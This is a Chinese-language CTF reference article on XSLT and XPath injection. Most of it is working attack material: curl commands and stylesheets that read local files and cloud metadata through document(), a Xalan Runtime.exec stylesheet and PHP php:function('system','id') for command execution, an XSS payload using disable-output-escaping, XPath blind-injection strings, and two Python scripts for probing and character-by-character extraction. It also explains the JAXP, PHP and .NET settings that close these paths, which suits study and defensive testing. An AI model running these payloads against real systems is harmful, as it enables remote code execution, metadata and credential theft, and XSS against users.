---
title: CTF Web - XSLT/XPath 注入（样式表 RCE 与盲注枚举）
categories: ["web"]
topics:
  - xsl:include/xsl:import/document() 的任意读取与 SSRF
  - Java/PHP/.NET 扩展函数 RCE 的开启条件
  - TransformerFactory 安全特性与外部访问限制
  - disable-output-escaping 导致的 XSS
  - XPath 盲注的布尔与字符枚举
  - libxslt/xsltproc 命令行利用
signals:
  - "xsl:stylesheet / xsl:transform"
  - "document() / xsl:include / xsl:import"
  - "xmlns:java=http://xml.apache.org/xalan/java"
  - "registerPHPFunctions / php:function"
  - "XsltSettings.EnableScript / msxsl:script"
  - "XPathException / Invalid expression"
load_when: 目标接受用户可控的 XSLT/XML、存在 XPath 查询拼接、报告导出或模板渲染使用 XSL 引擎，或需要判断 XSLT 能否读文件、发请求、执行命令时加载。
---
# XSLT/XPath 注入：样式表 RCE 与盲注枚举

> **适用版本**: Xalan-J 2.7.x、Saxon 9–12、PHP 8.2（ext-xsl / libxslt）、.NET Framework 4.8 与 .NET 8（`XslCompiledTransform`）、JDK 17（JAXP）
> **最后更新**: 2026-12-06
> **覆盖**: XSLT 文件读取与 SSRF、扩展函数 RCE 的三套门槛、JAXP 安全特性、输出转义与 XSS、XPath 盲注枚举、CLI 利用、与 XXE 的边界
> **参考**: 见文末「参考来源」

**目录**：[识别与 Triage](#识别与-triage) · [核心知识点](#核心知识点) · [攻击链与解题流程](#攻击链与解题流程) · [常见变体与绕过](#常见变体与绕过) · [工具与脚本模板](#工具与脚本模板) · [易错点与验证](#易错点与验证) · [进阶方向](#进阶方向) · [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 请求或响应里出现 `<xsl:stylesheet`、`<xsl:value-of`，报错含 `XSLT`、`XPath`、`TransformerException`。
- 存在「模板/报表/导出/PDF/SVG 转换」功能，用户能提交 XML 或选择样式表。
- 上传 `.xsl`/`.xslt` 被接受，或 `<?xml-stylesheet?>` 处理指令被服务端解析。
- 报错回显 XPath 表达式片段（`XPathException: ... near '...'`）——盲注可转报错型。
- 接口参数直接拼进 XPath：`/users?name=x` 后端是 `//user[name='x']`。
- 栈帧指纹：Java `com.sun.org.apache.xalan`，PHP `XSLTProcessor`，.NET `System.Xml.Xsl`。

### 5 分钟检查清单

```bash
T=http://target/report
# 1) 样式表是否用户可控：恒等变换返回 OK
printf '%s' '<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:output method="text"/><xsl:template match="/">OK</xsl:template></xsl:stylesheet>' > id.xsl
curl -sS -X POST "$T" -F 'xml=<a/>' -F 'xsl=@id.xsl' -w '\n%{http_code}\n'
# 2) 文件读取探针（需良构 XML 目标）
sed 's#OK#<xsl:copy-of select="document(@/etc/hostname@)"/>#' id.xsl | tr '@' "'" > read.xsl
curl -sS -X POST "$T" -F 'xsl=@read.xsl' --max-time 8 | head -5
# 3) SSRF 探针
sed 's#OK#<xsl:value-of select="document(@http://169.254.169.254/latest/meta-data/@)"/>#' id.xsl | tr '@' "'" > ssrf.xsl
curl -sS -X POST "$T" -F 'xsl=@ssrf.xsl' --max-time 8 | head -5
# 4) XSS：关闭输出转义
sed 's#OK#<xsl:value-of select="/x" disable-output-escaping="yes"/>#' id.xsl > xss.xsl
curl -sS -X POST "$T" -F 'xsl=@xss.xsl' --form-string 'xml=<x><script>alert(1)</script></x>'
# 5) XPath 注入：恒真 vs 恒假
curl -sS "$T?name=x%27%20or%20%271%27%3D%271"; curl -sS "$T?name=x%27%20and%20%271%27%3D%272"
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 覆盖样式表后返回自定义文本 | 样式表由请求决定，RCE 面打开 |
| `Failed to load external entity` | 外部文档访问被禁（或路径不存在） |
| 报错回显 XPath 片段 | 盲注可转报错型，枚举更快 |
| `<` 输出成 `&lt;` | 默认转义生效，XSS 需 `disable-output-escaping` |
| PHP 报 `PHP functions are not allowed` | 未调 `registerPHPFunctions()` |

## 核心知识点

### XSLT 的基本形状

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text"/>
  <xsl:template match="/">
    <xsl:value-of select="/root/name"/>                 <!-- 默认转义 -->
    <xsl:copy-of select="document('/etc/hostname')"/>   <!-- 引入外部文档 -->
  </xsl:template>
</xsl:stylesheet>
```

三件事决定攻击面：**能引入**（`xsl:include`/`xsl:import`/`document()`）、**能调外部函数**（实现相关扩展）、**能原样输出**（`disable-output-escaping`）。

### 任意读取与 SSRF：`document()` / `xsl:include` / `xsl:import`

- `document('file:///etc/passwd')` 返回节点集，要求目标是**良构 XML**；纯文本多数引擎解析失败（`not well-formed`）。可用目标：`/etc/hostname`、应用自身的 XML 配置、其他租户的 XML 数据。
- `document('http://169.254.169.254/latest/meta-data/...')` 只要返回良构 XML 就能读——云元数据、内部 SOAP、XML API 都是候选。
- `xsl:include`/`xsl:import` 的目标必须是 XSLT，但可用于**文件存在性探测**（存在→编译成功，不存在→IO 错误）、读其他样式表、包含攻击者自建样式表（分片投递 payload）。
- 读纯文本要看引擎：XSLT 2.0 的 `unparsed-text()`（Saxon）直读文本；XSLT 1.0 只能绕（读 XML 化日志）。

### 扩展函数 RCE 的三套门槛

| 栈 | 扩展入口 | 开启条件 | 典型语句 |
| --- | --- | --- | --- |
| Java + Xalan-J | `xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"` | 未开 `FEATURE_SECURE_PROCESSING` | `rt:exec(rt:getRuntime(),'id')` |
| Java + Saxon | `saxon:` 扩展、`xsl:evaluate` | 版本/配置相关，需实测 | 以版本为准 |
| PHP + ext-xsl | `php:function('system','id')` | 必须调过 `registerPHPFunctions()` | 同左 |
| .NET | `msxsl:script` 内嵌 C# | `XsltSettings.EnableScript=true` | 内嵌任意代码 |

门槛默认基本都关着——能打通通常是历史代码为了「模板里调外部函数」显式放宽了安全设置。

### JAXP 的两个开关（Java）

- `setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true)`：规范文档写明它限制「user defined style sheets and functions」，即关掉扩展函数这条 RCE 路。
- `XMLConstants.ACCESS_EXTERNAL_DTD` / `ACCESS_EXTERNAL_STYLESHEET`：取值 `"all"`（放行）、`""`（禁止）、或协议白名单（如 `"file,jar"`）；后者直接管 `xsl:import`、`xsl:include`、`document()`。
- **默认值规范写「implementation specific and therefore not specified」**——不能假设 JDK 默认安全，必须用探针实测。

### `xsl:value-of` 与 XSS

- `xsl:value-of` 默认转义（`<` → `&lt;`），把用户输入塞进模板不会立刻 XSS。
- `disable-output-escaping="yes"` 跳过序列化转义；输出为 HTML（`method="html"`）时，可控的 `<script>` 直接落地。
- 另一条链：`method="html"` + 用户控制属性值且属性未加引号，用空格注入事件处理器。
- 判定：对比加/不加 `disable-output-escaping` 两次响应，看 `<` 是否被实体化。

### XPath 盲注：布尔与字符枚举

```xpath
' or 1=1 or 'a'='a                                   # 恒真
' and 1=2 or 'a'='a                                  # 恒假
' or count(//user)=5 or '='                          # 行数
' or substring((//user[1]/password),1,1)='a' or '='   # 字符枚举
' or name(/*)='data' or '='                           # 根节点名
```

节奏：`count()` 定规模 → `string-length()` 定长度 → `substring()` 逐字符（可用 `contains()` 二分、`translate()` 缩字符集加速）。错误回显存在时，把 `substring()` 拼进必然触发异常的表达式即可报错型读取。

### libxslt / xsltproc 命令行与 XXE 边界

- `xsltproc sheet.xsl input.xml` 默认允许 `document()` 走网络（除非 `--nonet`），可让受害者机器外连；`--novalid`、`--stringparam` 会改变行为。
- `xsltproc` 不支持 Java 扩展；Xalan 的 `java:` 命名空间只在 JVM 生效——**CLI 通了不代表线上通**。
- 与 XXE 的边界：实体/DTD/OOB 外带见 `knowledge\web-xxe-deep.md`；交界点是 `document()` 与 `ACCESS_EXTERNAL_DTD`——同一 XML 入口，两套 loader 常只关了一套（「XXE 修了、XSLT 没修」）。探测顺序：先外部实体，再 `document()`。

## 攻击链与解题流程

### Step 1 判断「样式表是否用户可控」

**目的**：区分「服务端固定样式表 + 用户 XML」与「用户提供样式表」——只有后者谈得上 RCE。

**命令**：

```bash
curl -sS -X POST http://target/report -F 'xml=<a/>' -F 'xsl=@id.xsl' -w '\n%{http_code}\n'
printf '<xsl:stylesheet' | curl -sS -X POST http://target/report -F 'xsl=@-' -w '\n%{http_code}\n'
```

**失败分支**：
- 两次结果一致、非法样式表被忽略——样式表不可控，转 Step 5 的 XPath 注入或「上传 .xsl 后台转换」功能。
- 报「不支持的文件类型」——改 `filename` 扩展名与 `Content-Type`（`text/xml`、`application/xml`）。

### Step 2 `document()` 探针：文件读取与 SSRF

**目的**：确认外部访问开关是否打开（`ACCESS_EXTERNAL_STYLESHEET` / `EnableDocumentFunction` / `--nonet`）。

**命令**：

```bash
cat > probe.xsl <<'X'
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:output method="text"/><xsl:template match="/">
 <xsl:copy-of select="document('/etc/hostname')"/>
 <xsl:copy-of select="document('http://169.254.169.254/latest/meta-data/instance-id')"/>
</xsl:template></xsl:stylesheet>
X
curl -sS -X POST http://target/report -F 'xsl=@probe.xsl' -F 'xml=<a/>' --max-time 8
```

**失败分支**：
- `Failed to load external entity`——样式表 loader 被关；改用 `xsl:include` 探路径存在性（错误码不同）。
- 内网超时、外网成功——有出网限制，转 `file://` 读本地配置。

### Step 3 扩展函数：按栈试入口

**目的**：确认 `FEATURE_SECURE_PROCESSING` / `registerPHPFunctions` / `EnableScript` 是否被放宽。

**命令**：

```bash
cat > rce_java.xsl <<'X'
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime">
<xsl:output method="text"/><xsl:template match="/">
<xsl:value-of select="rt:exec(rt:getRuntime(),'id')"/></xsl:template></xsl:stylesheet>
X
curl -sS -X POST http://target/report -F 'xsl=@rce_java.xsl' -F 'xml=<a/>' -w '\n%{http_code}\n'
```

**失败分支**：
- Java 抛 `Cannot find external method`——扩展被 `FEATURE_SECURE_PROCESSING` 禁掉，转 Step 4。
- .NET 抛 `Script is not allowed`（默认）、PHP 抛 not allowed——对应开关未开，无解，别再试。

### Step 4 输出侧：XSS 与内容伪造

**目的**：把「能转换」变成「能在受害者浏览器执行 / 能伪造导出内容」。

**命令**：

```bash
cat > xss.xsl <<'X'
<?xml version="1.0"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
<xsl:output method="html"/><xsl:template match="/"><html><body>
<xsl:value-of select="/x" disable-output-escaping="yes"/>
</body></html></xsl:template></xsl:stylesheet>
X
curl -sS -X POST http://target/report -F 'xsl=@xss.xsl' --form-string 'xml=<x><script>alert(1)</script></x>' | head -8
```

**失败分支**：
- 输出被实体化——转属性上下文（`<a href="{$v}">`）而非文本节点。
- 响应是 `application/pdf`——改走「伪造导出内容」（发票金额、审计字段）。

### Step 5 XPath 注入：布尔 → 字符枚举

**目的**：绕开「样式表不可控」，从查询拼接点读数据。

**命令**：

```bash
U='http://target/users?name='
curl -sS "$U"x%27%20or%20%271%27%3D%271; curl -sS "$U"x%27%20and%20%271%27%3D%272
curl -sS "$U"x%27%20or%20count(//user)%3E0%20or%20%27%3D%27
# 逐字符：把 POS 与 CH 换成待测位置与字符
curl -sS "$U"x%27%20or%20substring((//user[1]/password),POS,1)%3D%27CH%27%20or%20%27%3D%27
```

**失败分支**：
- 恒真恒假一致——试闭合变体 `') or ('1'='1`、`" or "1"="1`。
- 全部 500——注入点可能不是 XPath，按 SQL 注入思路重测（`knowledge\web-sqli-waf-bypass.md`）。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `document()` 读本地 XML | loader 未禁外部文件 | `/etc/hostname`、应用 XML 配置 |
| `document()` SSRF | 同上且允许网络 | 云元数据、内部 XML 服务 |
| `xsl:include`/`xsl:import` | loader 允许外部文件 | 存在性探测、分片投递 payload |
| Xalan `java:` 扩展 | 未开 `FEATURE_SECURE_PROCESSING` | `rt:exec(rt:getRuntime(),'id')` |
| PHP `php:function` | 调过 `registerPHPFunctions()` | `php:function('system','id')` |
| .NET `msxsl:script` | `EnableScript=true` | 内嵌 C# 任意执行 |
| `disable-output-escaping` | 输出 HTML + 用户可控内容 | 文本节点直接 XSS |
| XPath 布尔盲注 | 输入拼接进 XPath | `or 1=1 or 'a'='a` |

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| xsltproc | 1.1.35+ | 本地验证 payload、看报错 | 与线上栈行为不同，只作第一轮 |
| python3 | 3.11+ | 批量提交样式表、盲注枚举 | `urllib` 或 `requests` |
| curl | 8.4+ | `-F` 传文件、`--form-string` 传原始 XML | 避免 multipart 改写 XML |
| Java 17 + xalan | 2.7.3 | 复现 `java:` 扩展与 JAXP 开关 | 用代码显式配置特性 |
| Burp | 2024+ | 逐字节改样式表、观察编译错误 | 定位 loader 边界 |

### 脚本 1：样式表能力探针

```python
#!/usr/bin/env python3
# xslt_probe.py <endpoint> <field> [xml] —— 一次跑完身份/读文件/SSRF/XSS 四类探针
import sys, urllib.parse, urllib.request
EP = sys.argv[1]; F = sys.argv[2] if len(sys.argv) > 2 else "xsl"
XML = sys.argv[3] if len(sys.argv) > 3 else "<a/>"
HEAD = '<?xml version="1.0"?><xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:output method="text"/><xsl:template match="/">'
T = {"identity": "OK",
     "file-read": "<xsl:copy-of select=\"document('/etc/hostname')\"/>",
     "ssrf": "<xsl:value-of select=\"document('http://169.254.169.254/latest/meta-data/')\"/>",
     "xss-raw": '<xsl:value-of select="/x" disable-output-escaping="yes"/>'}
def post(sheet):
    body = urllib.parse.urlencode({F: sheet, "xml": XML}).encode()
    req = urllib.request.Request(EP, data=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r: return r.status, r.read(300).decode("utf-8", "replace")
    except urllib.error.HTTPError as e: return e.code, e.read(300).decode("utf-8", "replace")
for k, v in T.items():
    c, t = post(HEAD + v + "</xsl:template></xsl:stylesheet>")
    print(f"[{k:10s}] {c} {t.strip()[:110]!r}")
```

### 脚本 2：XPath 布尔盲注枚举

```python
#!/usr/bin/env python3
# xpath_blind.py <prefix_url> <xpath> [maxlen] —— prefix 中用 EXTRA 占位
import sys, urllib.request
BASE, EXPR = sys.argv[1], sys.argv[2]
MAXLEN = int(sys.argv[3]) if len(sys.argv) > 3 else 32
CHARS = "abcdefghijklmnopqrstuvwxyz0123456789_@.-"
TRUE_SIG = "admin"   # 换成「恒真响应」独有字符串
def hit(extra):
    try:
        with urllib.request.urlopen(BASE.replace("EXTRA", extra), timeout=10) as r:
            return TRUE_SIG in r.read().decode("utf-8", "replace")
    except Exception: return False
out = ""
for pos in range(1, MAXLEN + 1):
    f = next((c for c in CHARS if hit(f"substring({EXPR},{pos},1)='{c}'")), "")
    if not f: break
    out += f; print(f"\r{out}", end="", flush=True)
print(f"\n=> {out}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 `document()` 读纯文本 | `not well-formed` 报错 | 换 `/etc/hostname` 这类良构 XML |
| CLI 通了就认定线上通 | xsltproc 成功、请求 500 | 在目标栈重发（限制各不相同） |
| 假设 JDK 默认安全 | 以为外部访问默认禁止 | 规范写 implementation specific，只能探针实测 |
| 混淆两个安全特性 | 只设了 secure processing 就以为 loader 关闭 | 分别测 `document()` 与 `xsl:include` |
| PHP 未 `registerPHPFunctions` | `php:function` 报 not allowed | 查看代码是否调用该方法 |
| 把 `xsl:value-of` 当必然 XSS | 输出变成 `&lt;` | 加 `disable-output-escaping` 再比一次 |
| `-F` 发 XML 被改写 | 服务端说 XML 解析失败 | 用 `--form-string` 或裸 body |
| 盲注信号选错 | 枚举全空或全命中 | 先用 `1=1`/`1=2` 确认差异特征串 |
| 跳过 `count()` 探测 | 枚举不存在的节点 | 先 `count(//user)` 再按索引取 |

## 进阶方向

1. **loader 开关矩阵**：同一入口分别用 `document()`、`xsl:include`、外部 DTD 探针，判断三个 loader 各自状态（常见只修一个）。
2. **样式表分片投递**：用 `xsl:import` 链把 payload 拆进多个可控文件，绕过只检查首包的检测。
3. **导出侧影响**：把 XSLT 注入落到 PDF/发票/审计报告内容伪造，比 XSS 更接近实战收益。
4. **引擎指纹化**：用同一表达式在各引擎的不同报错建指纹表（Xalan/Saxon/libxslt/.NET），决定打哪个扩展入口。

## 参考来源

- W3C XSLT 1.0 规范（`xsl:include`/`xsl:import`/`document()` 与 `disable-output-escaping`）— https://www.w3.org/TR/xslt/（访问于 2026-12-06）
- W3C XPath 1.0 规范（`count()`/`substring()`/`name()` 函数定义）— https://www.w3.org/TR/xpath/（访问于 2026-12-06）
- Oracle JAXP `TransformerFactory`（`FEATURE_SECURE_PROCESSING` 与外部访问限制）— https://docs.oracle.com/en/java/javase/17/docs/api/java.xml/javax/xml/transform/TransformerFactory.html（访问于 2026-12-06）
- Oracle JAXP `XMLConstants`（`ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_STYLESHEET` 取值语义）— https://docs.oracle.com/en/java/javase/17/docs/api/java.xml/javax/xml/XMLConstants.html（访问于 2026-12-06）
- PHP `XSLTProcessor::registerPHPFunctions`（`php:function` 的开启前提）— https://www.php.net/manual/en/xsltprocessor.registerphpfunctions.php（访问于 2026-12-06）
- PHP `XSLTProcessor::importStylesheet`（用户可控样式表入口）— https://www.php.net/manual/en/xsltprocessor.importstylesheet.php（访问于 2026-12-06）
- .NET `XsltSettings`（`EnableScript`/`EnableDocumentFunction` 默认值与 `TrustedXslt`）— https://learn.microsoft.com/en-us/dotnet/api/system.xml.xsl.xsltsettings（访问于 2026-12-06）
- Apache Xalan-J 扩展机制（`http://xml.apache.org/xalan/java` 命名空间）— https://xml.apache.org/xalan-j/extensions.html（访问于 2026-12-06）
- libxslt 项目（`xsltproc` 与 `--nonet` 行为）— https://gitlab.gnome.org/GNOME/libxslt（访问于 2026-12-06）

<!-- 边界：实体/DTD/盲 XXE 外带见 web-xxe-deep.md；SQL 注入见 web-sqli-waf-bypass.md；本文只讲样式表与 XPath 语义。 -->
